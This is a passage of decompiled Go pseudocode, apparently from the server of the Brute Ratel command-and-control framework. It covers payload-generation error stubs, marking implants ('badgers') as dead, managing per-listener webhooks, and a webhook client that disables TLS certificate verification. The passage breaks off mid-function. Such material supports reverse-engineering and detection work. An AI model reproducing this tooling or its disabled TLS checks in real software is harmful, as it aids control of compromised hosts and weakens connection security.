  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"Invalid profile for generating staged payload", 45);
}


/* ---- main.br_payloadgen.func3  @ ./brute_listener_api.go:3882  ---- */


/* ---- main.br_payloadgen.func4  @ ./brute_listener_api.go:3894  ---- */


/* ---- main.br_payloadgen.func5  @ ./brute_listener_api.go:3904  ---- */


/* ---- main.br_payloadgen.func6  @ ./brute_listener_api.go:3918  ---- */


/* ---- main.br_payloadgen.func7  @ ./brute_listener_api.go:3929  ---- */


/* ---- main.br_payloadgen.func8  @ ./brute_listener_api.go:3984  ---- */
// main.br_payloadgen.func8
__int64 __golang main.br_payloadgen.func8(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"Do you have the necessary permissions to write to /tmp/?", 56);
}


/* ---- main.br_payloadgen.func9  @ ./brute_listener_api.go:3987  ---- */


/* ---- main.br_payloadgen.func10  @ ./brute_listener_api.go:3989  ---- */
// main.br_payloadgen.func10
__int64 __golang main.br_payloadgen.func10(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"Do you have the necessary permissions to write to /tmp/?", 56);
}


/* ---- main.br_payloadgen.func11  @ ./brute_listener_api.go:4010  ---- */
// main.br_payloadgen.func11
__int64 __golang main.br_payloadgen.func11(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"Do you have the necessary permissions to write to /tmp/?", 56);
}


/* ---- main.br_payloadgen.func12  @ ./brute_listener_api.go:4014  ---- */


/* ---- main.br_payloadgen.func13  @ ./brute_listener_api.go:4016  ---- */
// main.br_payloadgen.func13
__int64 __golang main.br_payloadgen.func13(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"Do you have the necessary permissions to write to /tmp/?", 56);
}


/* ---- main.br_payloadgen.func14  @ ./brute_listener_api.go:4042  ---- */


/* ---- main.br_payloadgen.func15  @ ./brute_listener_api.go:4068  ---- */


/* ---- main.br_payloadgen.func16  @ ./brute_listener_api.go:4073  ---- */


/* ---- main.br_mark_dead  @ ./brute_listener_api.go:4088  ---- */
// main.br_mark_dead
__int64 __golang main.br_mark_dead(__int64 a1, __int64 a2, __int64 a3)
{
  __int64 v3; // r14
  _QWORD *v4; // rax
  void *v5; // rdx
  _QWORD *v6; // rax
  void *v7; // rcx
  _QWORD *v8; // rax
  __int64 v9; // rdx
  void **v10; // r11
  __int64 *v11; // rdx
  __int64 v12; // rcx
  __int64 v13; // rdi
  _QWORD *v14; // rax
  _QWORD *v15; // rax
  void *v16; // rsi
  _QWORD *v17; // rax
  void *v18; // rcx
  _QWORD *v19; // rax
  __int64 v20; // rcx
  void **v21; // r11
  __int64 v22; // rbx
  __int64 v24; // [rsp+0h] [rbp-40h]
  __int64 v25; // [rsp+8h] [rbp-38h]
  __int64 v26; // [rsp+10h] [rbp-30h]
  __int64 v27; // [rsp+18h] [rbp-28h]
  __int64 v28; // [rsp+20h] [rbp-20h]
  __int64 v29; // [rsp+20h] [rbp-20h]
  __int64 v30; // [rsp+28h] [rbp-18h]
  __int64 v31; // [rsp+30h] [rbp-10h]
  _UNKNOWN *retaddr; // [rsp+40h] [rbp+0h] BYREF
  __int64 v33; // [rsp+48h] [rbp+8h]
  __int64 v34; // [rsp+50h] [rbp+10h]
  __int64 v35; // [rsp+58h] [rbp+18h]
  __QWORD__BYTE v36; // 0:kr00_16.16

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v3 + 16) )
  {
    v33 = a1;
    v34 = a2;
    v35 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v33;
    a2 = v34;
    a3 = v35;
  }
  v31 = a2;
  v30 = a3;
  v25 = a1;
  v26 = runtime.makemap_small(a1);
  v4 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v26, "access", 6);
  *v4 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v5 = (void *)v4[1];
    *runtime.gcWriteBarrier1() = v5;
  }
  v4[1] = &unk_B2D6C8;
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v26, "status", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C0;
  v28 = runtime.convT64(v25);
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v26, "task", 4);
  *v8 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v10 = runtime.gcWriteBarrier2();
    v9 = v28;
    *v10 = (void *)v28;
    v10[1] = (void *)v8[1];
  }
  else
  {
    v9 = v28;
  }
  v8[1] = v9;
  v36 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v30, "mark_dead", 9);
  if ( v36._1 != 0 )
  {
    if ( *(RTYPE **)v36._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v36._0, &RTYPE_string, &`RTYPE_interface {}`);
    v11 = *(__int64 **)(v36._0 + 8LL);
    v12 = *v11;
    v27 = *v11;
    v13 = v11[1];
    v24 = v13;
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    {
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v12 = v27;
      v13 = v24;
    }
    if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, v12, v13)._1 != 0 )
    {
      v14 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, v27, v24);
      if ( (RTYPE *)*v14 != &`RTYPE_map[string]interface {}` )
        runtime.panicdottypeE(*v14, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
      v15 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v14[1], "dead", 4);
      *v15 = &RTYPE_bool;
      if ( dword_B89DB0 != 0 )
      {
        v16 = (void *)v15[1];
        *runtime.gcWriteBarrier1() = v16;
      }
      v15[1] = &unk_B2D6C8;
      v17 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v26, "status", 6);
      *v17 = &RTYPE_bool;
      if ( dword_B89DB0 != 0 )
      {
        v18 = (void *)v17[1];
        *runtime.gcWriteBarrier1() = v18;
      }
      v17[1] = &unk_B2D6C8;
      v29 = runtime.convTstring(v27, v24);
      v19 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v26, &unk_84C0FC, 3);
      *v19 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v21 = runtime.gcWriteBarrier2();
        v20 = v29;
        *v21 = (void *)v29;
        v21[1] = (void *)v19[1];
      }
      else
      {
        v20 = v29;
      }
      v19[1] = v20;
    }
    v22 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v22 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v22);
  }
  return main.write_websocket(v31, v26);
}


/* ---- main.br_manage_webhook  @ ./brute_listener_api.go:4109  ---- */
// main.br_manage_webhook
__int64 __golang main.br_manage_webhook(__int64 a1, __int64 a2, __int64 a3, __int64 a4, __int64 a5)
{
  __int64 v5; // r14
  _QWORD *v6; // rax
  void *v7; // rdx
  _QWORD *v8; // rax
  void *v9; // rcx
  _QWORD *v10; // rax
  __int64 v11; // rdx
  void **v12; // r11
  __int64 v13; // rax
  __int64 v14; // rsi
  __int64 v15; // rax
  char v16; // si
  __int64 v17; // rax
  __int64 *v18; // rsi
  __int64 v19; // r8
  __int64 v20; // rsi
  __int64 v21; // rax
  __int64 *v22; // rsi
  __int64 v23; // r8
  __int64 v24; // rsi
  __int64 v25; // rax
  unsigned __int8 v26; // si
  __int64 v27; // rax
  unsigned __int8 v28; // cl
  __int64 v29; // rax
  _QWORD *v30; // rax
  __int64 v31; // rsi
  void **v32; // r11
  _QWORD *v33; // rax
  void *v34; // rsi
  _QWORD *v35; // rax
  void *v36; // rsi
  _QWORD *v37; // rax
  __int64 v38; // rsi
  void **v39; // r11
  __int64 v40; // rbx
  _QWORD *v41; // rax
  void *v42; // rcx
  _QWORD *v43; // rax
  __int64 v44; // rdx
  void **v45; // r11
  __int64 v46; // rax
  __int64 v47; // rax
  __int64 v48; // rax
  uint8 *v49; // rcx
  __int64 v50; // rax
  char v51; // si
  __int64 v52; // rax
  __int64 *v53; // rsi
  __int64 v54; // r8
  __int64 v55; // rsi
  __int64 v56; // rbx
  _QWORD *v57; // rax
  void *v58; // rcx
  __int64 v59; // rax
  __int64 v60; // rax
  void **v61; // r11
  unsigned __int8 v63; // [rsp+0h] [rbp-D2h]
  unsigned __int8 v64; // [rsp+1h] [rbp-D1h]
  __int64 v65; // [rsp+2h] [rbp-D0h]
  __int64 v66; // [rsp+Ah] [rbp-C8h]
  __int64 v67; // [rsp+12h] [rbp-C0h]
  __int64 v68; // [rsp+1Ah] [rbp-B8h]
  __int64 v69; // [rsp+22h] [rbp-B0h]
  __int64 v70; // [rsp+2Ah] [rbp-A8h]
  __int64 v71; // [rsp+32h] [rbp-A0h]
  __int64 v72; // [rsp+3Ah] [rbp-98h]
  __int64 v73; // [rsp+42h] [rbp-90h]
  uint8 *v74; // [rsp+52h] [rbp-80h] BYREF
  __int64 v75; // [rsp+5Ah] [rbp-78h]
  __int64 v76; // [rsp+62h] [rbp-70h]
  __int64 v77; // [rsp+6Ah] [rbp-68h]
  __int64 v78; // [rsp+72h] [rbp-60h]
  __int128 v79; // [rsp+7Ah] [rbp-58h] BYREF
  __int128 v80; // [rsp+8Ah] [rbp-48h]
  __int128 v81; // [rsp+9Ah] [rbp-38h] BYREF
  __int128 v82; // [rsp+AAh] [rbp-28h]
  __int128 v83; // [rsp+BAh] [rbp-18h]
  __int64 v84; // [rsp+DAh] [rbp+8h]
  __int64 v85; // [rsp+E2h] [rbp+10h]
  __int64 v86; // [rsp+E2h] [rbp+10h]
  __int64 v87; // [rsp+EAh] [rbp+18h]
  __int64 v88; // [rsp+EAh] [rbp+18h]
  __int64 v89; // [rsp+F2h] [rbp+20h]
  __int64 v90; // [rsp+FAh] [rbp+28h]
  `struct { F uintptr; .autotmp_43 string }` *`p_struct { F uintptr; .autotmp_43 string }`; // 0:rax.8
  _2__QWORDs v92; // 0:kr00_16.16
  _2__QWORDs v93; // 0:kr10_16.16

  while ( (unsigned __int64)&v74 <= *(_QWORD *)(v5 + 16) )
  {
    v84 = a1;
    v86 = a2;
    v88 = a3;
    v89 = a4;
    v90 = a5;
    runtime.morestack_noctxt(a1);
    a1 = v84;
    a2 = v86;
    a3 = v88;
    a4 = v89;
    a5 = v90;
  }
  v78 = a4;
  v85 = a2;
  v87 = a3;
  v77 = a5;
  v68 = a1;
  v69 = runtime.makemap_small(a1);
  v6 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v69, "access", 6);
  *v6 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v7 = (void *)v6[1];
    *runtime.gcWriteBarrier1() = v7;
  }
  v6[1] = &unk_B2D6C8;
  v8 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v69, "status", 6);
  *v8 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v9 = (void *)v8[1];
    *runtime.gcWriteBarrier1() = v9;
  }
  v8[1] = &unk_B2D6C0;
  v76 = runtime.convT64(v68);
  v10 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v69, "task", 4);
  *v10 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v12 = runtime.gcWriteBarrier2();
    v11 = v76;
    *v12 = (void *)v76;
    v12[1] = (void *)v10[1];
  }
  else
  {
    v11 = v76;
  }
  v10[1] = v11;
  v13 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v77, "webhook", 7);
  if ( *(RTYPE **)v13 == &`RTYPE_map[string]interface {}` )
    v14 = *(_QWORD *)(v13 + 8);
  else
    v14 = 0;
  if ( *(RTYPE **)v13 == &`RTYPE_map[string]interface {}` )
  {
    v71 = v14;
    v15 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v14, "start", 5);
    if ( *(RTYPE **)v15 == &RTYPE_bool )
      v16 = **(_BYTE **)(v15 + 8);
    else
      v16 = 0;
    if ( *(RTYPE **)v15 == &RTYPE_bool )
    {
      if ( v16 != 0 )
      {
        v17 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v71, "listener", 8);
        if ( *(RTYPE **)v17 == &RTYPE_string )
        {
          v18 = *(__int64 **)(v17 + 8);
          v19 = *v18;
          v20 = v18[1];
        }
        else
        {
          v20 = 0;
          v19 = 0;
        }
        if ( *(RTYPE **)v17 == &RTYPE_string )
        {
          v67 = v20;
          v73 = v19;
          v21 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v71, "webhook_host", 12);
          if ( *(RTYPE **)v21 == &RTYPE_string )
          {
            v22 = *(__int64 **)(v21 + 8);
            v23 = *v22;
            v24 = v22[1];
          }
          else
          {
            v24 = 0;
            v23 = 0;
          }
          if ( *(RTYPE **)v21 == &RTYPE_string )
          {
            v65 = v24;
            v70 = v23;
            v25 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v71, "badger_init", 11);
            v26 = *(RTYPE **)v25 == &RTYPE_bool ? **(_BYTE **)(v25 + 8) : 0;
            if ( *(RTYPE **)v25 == &RTYPE_bool )
            {
              v64 = v26;
              v27 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v71, "badger_log", 10);
              v28 = *(RTYPE **)v27 == &RTYPE_bool ? **(_BYTE **)(v27 + 8) : 0;
              if ( *(RTYPE **)v27 == &RTYPE_bool )
              {
                v63 = v28;
                v29 = (unsigned int)__sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1);
                if ( (_DWORD)v29 != 0 )
                  `sync.(*Mutex).lockSlow`(&stru_B898E8);
                v75 = runtime.makemap_small(v29);
                v76 = runtime.convTstring(v70, v65);
                v30 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v75, "webhook_host", 12);
                *v30 = &RTYPE_string;
                v74 = (uint8 *)&unk_B2D6C0 + 8 * v64;
                if ( dword_B89DB0 != 0 )
                {
                  v32 = runtime.gcWriteBarrier2();
                  v31 = v76;
                  *v32 = (void *)v76;
                  v32[1] = (void *)v30[1];
                }
                else
                {
                  v31 = v76;
                }
                v30[1] = v31;
                v33 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v75, "badger_init", 11);
                *v33 = &RTYPE_bool;
                if ( dword_B89DB0 != 0 )
                {
                  v34 = (void *)v33[1];
                  *runtime.gcWriteBarrier1() = v34;
                }
                v33[1] = v74;
                v35 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v75, "badger_log", 10);
                *v35 = &RTYPE_bool;
                if ( dword_B89DB0 != 0 )
                {
                  v36 = (void *)v35[1];
                  *runtime.gcWriteBarrier1() = v36;
                }
                v35[1] = (char *)&unk_B2D6C0 + 8 * v63;
                v37 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, qword_B590F8, v73, v67);
                *v37 = &`RTYPE_map[string]interface {}`;
                if ( dword_B89DB0 != 0 )
                {
                  v39 = runtime.gcWriteBarrier2();
                  v38 = v75;
                  *v39 = (void *)v75;
                  v39[1] = (void *)v37[1];
                }
                else
                {
                  v38 = v75;
                }
                v37[1] = v38;
                v40 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
                if ( (_DWORD)v40 != 0 )
                  `sync.(*Mutex).unlockSlow`(&stru_B898E8, v40);
                v41 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v69, "status", 6);
                *v41 = &RTYPE_bool;
                if ( dword_B89DB0 != 0 )
                {
                  v42 = (void *)v41[1];
                  *runtime.gcWriteBarrier1() = v42;
                }
                v41[1] = &unk_B2D6C8;
                v76 = runtime.convTstring(v73, v67);
                v43 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v69, "listener", 8);
                *v43 = &RTYPE_string;
                if ( dword_B89DB0 != 0 )
                {
                  v45 = runtime.gcWriteBarrier2();
                  v44 = v76;
                  *v45 = (void *)v76;
                  v45[1] = (void *)v43[1];
                }
                else
                {
                  v44 = v76;
                }
                v43[1] = v44;
                v81 = 0;
                v82 = 0;
                v83 = 0;
                v46 = runtime.convTstring(v73, v67);
                *(_QWORD *)&v81 = &RTYPE_string;
                *((_QWORD *)&v81 + 1) = v46;
                v47 = runtime.convTstring(v70, v65);
                *(_QWORD *)&v82 = &RTYPE_string;
                *((_QWORD *)&v82 + 1) = v47;
                v48 = runtime.convTstring(v85, v87);
                *(_QWORD *)&v83 = &RTYPE_string;
                *((_QWORD *)&v83 + 1) = v48;
                v92 = fmt.Sprintf("Webhook enabled: '%s' => %s by %s", 33, &v81, 3, 3);
                v74 = (uint8 *)v92._0;
                `p_struct { F uintptr; .autotmp_43 string }` = (`struct { F uintptr; .autotmp_43 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_43 string }`);
                `p_struct { F uintptr; .autotmp_43 string }`->.F = (uintptr)main.br_manage_webhook.func1;
                `p_struct { F uintptr; .autotmp_43 string }`->.autotmp_43.len = v92._1;
                if ( dword_B89DB0 == 0 )
                {
                  v49 = v74;
LABEL_74:
                  `p_struct { F uintptr; .autotmp_43 string }`->.autotmp_43.str = v49;
                  runtime.newproc(`p_struct { F uintptr; .autotmp_43 string }`);
                  return main.write_websocket(v78, v69);
                }
                goto LABEL_73;
              }
            }
          }
        }
      }
    }
    else
    {
      v50 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v71, "stop", 4);
      if ( *(RTYPE **)v50 == &RTYPE_bool )
        v51 = **(_BYTE **)(v50 + 8);
      else
        v51 = 0;
      if ( *(RTYPE **)v50 == &RTYPE_bool && v51 != 0 )
      {
        v52 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v71, "listener", 8);
        if ( *(RTYPE **)v52 == &RTYPE_string )
        {
          v53 = *(__int64 **)(v52 + 8);
          v54 = *v53;
          v55 = v53[1];
        }
        else
        {
          v55 = 0;
          v54 = 0;
        }
        if ( *(RTYPE **)v52 == &RTYPE_string )
        {
          v66 = v55;
          v72 = v54;
          if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
          {
            `sync.(*Mutex).lockSlow`(&stru_B898E8);
            v55 = v66;
            v54 = v72;
          }
          runtime.mapdelete_faststr(&`RTYPE_map[string]interface {}`, qword_B590F8, v54, v55);
          v56 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
          if ( (_DWORD)v56 != 0 )
            `sync.(*Mutex).unlockSlow`(&stru_B898E8, v56);
          v57 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v69, "status", 6);
          *v57 = &RTYPE_bool;
          if ( dword_B89DB0 != 0 )
          {
            v58 = (void *)v57[1];
            *runtime.gcWriteBarrier1() = v58;
          }
          v57[1] = &unk_B2D6C8;
          v79 = 0;
          v80 = 0;
          v59 = runtime.convTstring(v72, v66);
          *(_QWORD *)&v79 = &RTYPE_string;
          *((_QWORD *)&v79 + 1) = v59;
          v60 = runtime.convTstring(v85, v87);
          *(_QWORD *)&v80 = &RTYPE_string;
          *((_QWORD *)&v80 + 1) = v60;
          v93 = fmt.Sprintf("Webhook disabled: '%s' by %s", 28, &v79, 2, 2);
          v74 = (uint8 *)v93._0;
          `p_struct { F uintptr; .autotmp_43 string }` = (`struct { F uintptr; .autotmp_43 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_44 string }`);
          `p_struct { F uintptr; .autotmp_43 string }`->.F = (uintptr)main.br_manage_webhook.func2;
          `p_struct { F uintptr; .autotmp_43 string }`->.autotmp_43.len = v93._1;
          if ( dword_B89DB0 == 0 )
          {
            v49 = v74;
            goto LABEL_74;
          }
LABEL_73:
          v61 = runtime.gcWriteBarrier1();
          v49 = v74;
          *v61 = v74;
          goto LABEL_74;
        }
      }
    }
  }
  return main.write_websocket(v78, v69);
}


/* ---- main.br_manage_webhook.func1  @ ./brute_listener_api.go:4132  ---- */


/* ---- main.br_manage_webhook.func2  @ ./brute_listener_api.go:4145  ---- */


/* ---- main.webhook_connect  @ ./brute_listener_api.go:4154  ---- */
// main.webhook_connect
__int64 __golang main.webhook_connect(
        __int64 a1,
        __int64 a2,
        __int64 a3,
        __int64 a4,
        __int64 a5,
        __int64 a6,
        void *a7,
        char a8,
        __int64 a9,
        __int64 a10,
        __int64 a11)
{
  __int64 v11; // r14
  `net/http.Transport` *v12; // rcx
  void **v13; // r11
  `net/http.Client` *v14; // rbx
  `net/http.Transport` *v15; // rsi
  void **v16; // r11
  unsigned __int64 v17; // rcx
  char v18; // dl
  char v19; // al
  _QWORD *v20; // rax
  __int64 v21; // rdx
  void **v22; // r11
  _QWORD *v23; // rax
  void *v24; // rcx
  void **v25; // r11
  uint8 *v26; // rdx
  void **v27; // r11
  __int64 v28; // rcx
  __int64 v29; // rax
  __int64 v30; // rax
  uint8 *v31; // rcx
  void **v32; // r11
  __int64 v33; // rax
  unsigned __int64 v34; // rsi
  __int64 v35; // rdi
  __int64 v36; // rcx
  unsigned __int64 v37; // rbx
  _QWORD *v38; // rax
  __int64 v39; // rdx
  void **v40; // r11
  _QWORD *v41; // rax
  __int64 v42; // rdx
  void **v43; // r11
  _QWORD *v44; // rax
  __int64 v45; // rdx
  void **v46; // r11
  uint8 *v47; // rdx
  void **v48; // r11
  __int64 v49; // rcx
  __int64 v50; // rax
  __int64 v51; // rax
  uint8 *v52; // rcx
  void **v53; // r11
  unsigned __int8 v54; // r9
  char v55; // r9
  __int64 v56; // rax
  __int64 v57; // rcx
  __int64 result; // rax
  __int64 v59; // rax
  __int64 v60; // [rsp+48h] [rbp-158h]
  __int64 v61; // [rsp+70h] [rbp-130h]
  __int64 v62; // [rsp+70h] [rbp-130h]
  char v63[8]; // [rsp+88h] [rbp-118h] BYREF
  char v64; // [rsp+90h] [rbp-110h] BYREF
  char v65[32]; // [rsp+A8h] [rbp-F8h] BYREF
  __int64 v66; // [rsp+C8h] [rbp-D8h]
  uint8 *v67; // [rsp+D0h] [rbp-D0h]
  uint8 *v68; // [rsp+D8h] [rbp-C8h]
  `net/http.Client` *v69; // [rsp+E0h] [rbp-C0h]
  __int64 v70; // [rsp+E8h] [rbp-B8h]
  __int64 v71; // [rsp+F0h] [rbp-B0h]
  __int64 v72; // [rsp+F8h] [rbp-A8h]
  __int64 v73; // [rsp+100h] [rbp-A0h]
  uint8 *v74; // [rsp+108h] [rbp-98h]
  `net/http.Transport` *`p_net/http.Transport`; // [rsp+110h] [rbp-90h]
  __int128 v76; // [rsp+118h] [rbp-88h] BYREF
  __int128 v77; // [rsp+128h] [rbp-78h]
  _QWORD v78[13]; // [rsp+138h] [rbp-68h] BYREF
  __int64 v79; // [rsp+1B8h] [rbp+18h]
  __int64 v80; // [rsp+1B8h] [rbp+18h]
  __int64 v81; // [rsp+1C0h] [rbp+20h]
  __int64 v82; // [rsp+1C0h] [rbp+20h]
  __int64 v83; // [rsp+1C8h] [rbp+28h]
  __int64 v84; // [rsp+1C8h] [rbp+28h]
  __int64 v85; // [rsp+1D0h] [rbp+30h]
  __int64 v86; // [rsp+1D0h] [rbp+30h]
  __int64 v87; // [rsp+1D8h] [rbp+38h]
  __int64 v88; // [rsp+1D8h] [rbp+38h]
  __int64 v89; // [rsp+1E0h] [rbp+40h]
  __int64 v90; // [rsp+1E0h] [rbp+40h]
  void *v91; // [rsp+1E8h] [rbp+48h]
  void *v92; // [rsp+1E8h] [rbp+48h]
  char v93; // [rsp+1F0h] [rbp+50h]
  char v94; // [rsp+1F0h] [rbp+50h]
  `crypto/tls.Config` *`p_crypto/tls.Config`; // 0:rax.8
  `net/http.Client` *`p_net/http.Client`; // 0:rax.8
  bytes.Buffer *p_bytes.Buffer; // 0:rax.8
  `struct { F uintptr; .autotmp_45 string }` *`p_struct { F uintptr; .autotmp_45 string }`; // 0:rax.8
  bytes.Buffer *v99; // 0:rax.8
  `struct { F uintptr; .autotmp_46 string }` *`p_struct { F uintptr; .autotmp_46 string }`; // 0:rax.8
  _2__QWORDs v101; // 0:kr20_16.16
  _2__QWORDs v102; // 0:kr30_16.16
  _2__QWORDs v103; // 0:kr60_16.16
  _2__QWORDs v104; // 0:kr80_16.16
  _2__QWORDs v105; // 0:kr90_16.16
  _2__QWORDs v106; // 0:krC0_16.16
  _2__QWORDs v107; // 0:krD0_16.16
  _2__QWORDs v108; // 0:krE0_16.16
  _3__QWORDs v109; // 0:kr00_24.24
  _3__QWORDs v110; // 0:kr40_24.24
  _3__QWORDs v111; // 0:krA0_24.24

  while ( (unsigned __int64)&v64 <= *(_QWORD *)(v11 + 16) )
  {
    v80 = a1;
    v82 = a2;
    v84 = a3;
    v86 = a4;
    v88 = a5;
    v90 = a6;
    v92 = a7;
    v94 = a8;
    runtime.morestack_noctxt(a1);
    a1 = v80;
    a2 = v82;
    a3 = v84;
    a4 = v86;
    a5 = v88;
    a6 = v90;
    a7 = v92;
    a8 = v94;
  }
  v93 = a8;
  v91 = a7;
  v89 = a6;
  v87 = a5;
  v81 = a2;
  v79 = a1;
  v85 = a4;
  v83 = a3;
  `p_net/http.Transport` = (`net/http.Transport` *)runtime.newobject(&`RTYPE_net/http.Transport`);
  `p_crypto/tls.Config` = (`crypto/tls.Config` *)runtime.newobject(&`RTYPE_crypto/tls.Config`);
  `p_crypto/tls.Config`->InsecureSkipVerify = true;
  if ( dword_B89DB0 != 0 )
  {
    v13 = runtime.gcWriteBarrier2();
    *v13 = `p_crypto/tls.Config`;
    v12 = `p_net/http.Transport`;
    v13[1] = `p_net/http.Transport`->TLSClientConfig;
  }
  else
  {
    v12 = `p_net/http.Transport`;
  }
  v12->TLSClientConfig = `p_crypto/tls.Config`;
  `p_net/http.Client` = (`net/http.Client` *)runtime.newobject(&`RTYPE_net/http.Client`);
  `p_net/http.Client`->Transport.tab = `go.itab.*http.Transport,*http.RoundTripper`;
  if ( dword_B89DB0 != 0 )
  {
    v16 = runtime.gcWriteBarrier1();
    v15 = `p_net/http.Transport`;
    *v16 = `p_net/http.Transport`;
  }
  else
  {
    v15 = `p_net/http.Transport`;
  }
  v69 = `p_net/http.Client`;
  `p_net/http.Client`->Transport.data = v15;
  if ( v93 != 0 )
  {
    v71 = runtime.makemap_small(`p_net/http.Client`);
    v73 = runtime.convTstring(v83, v85);
    v20 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v71, "badger", 6);
    *v20 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v22 = runtime.gcWriteBarrier2();
      v21 = v73;
      *v22 = (void *)v73;
      v22[1] = (void *)v20[1];
    }
    else
    {
      v21 = v73;
    }
    v20[1] = v21;
    v23 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v71, "badger_config", 13);
    *v23 = &`RTYPE_map[string]interface {}`;
    if ( dword_B89DB0 != 0 )
    {
      v25 = runtime.gcWriteBarrier2();
      v24 = v91;
      *v25 = v91;
      v25[1] = (void *)v23[1];
    }
    else
    {
      v24 = v91;
    }
    v23[1] = v24;
    v110 = `encoding/json.Marshal`(&`RTYPE_map[string]interface {}`, v71);
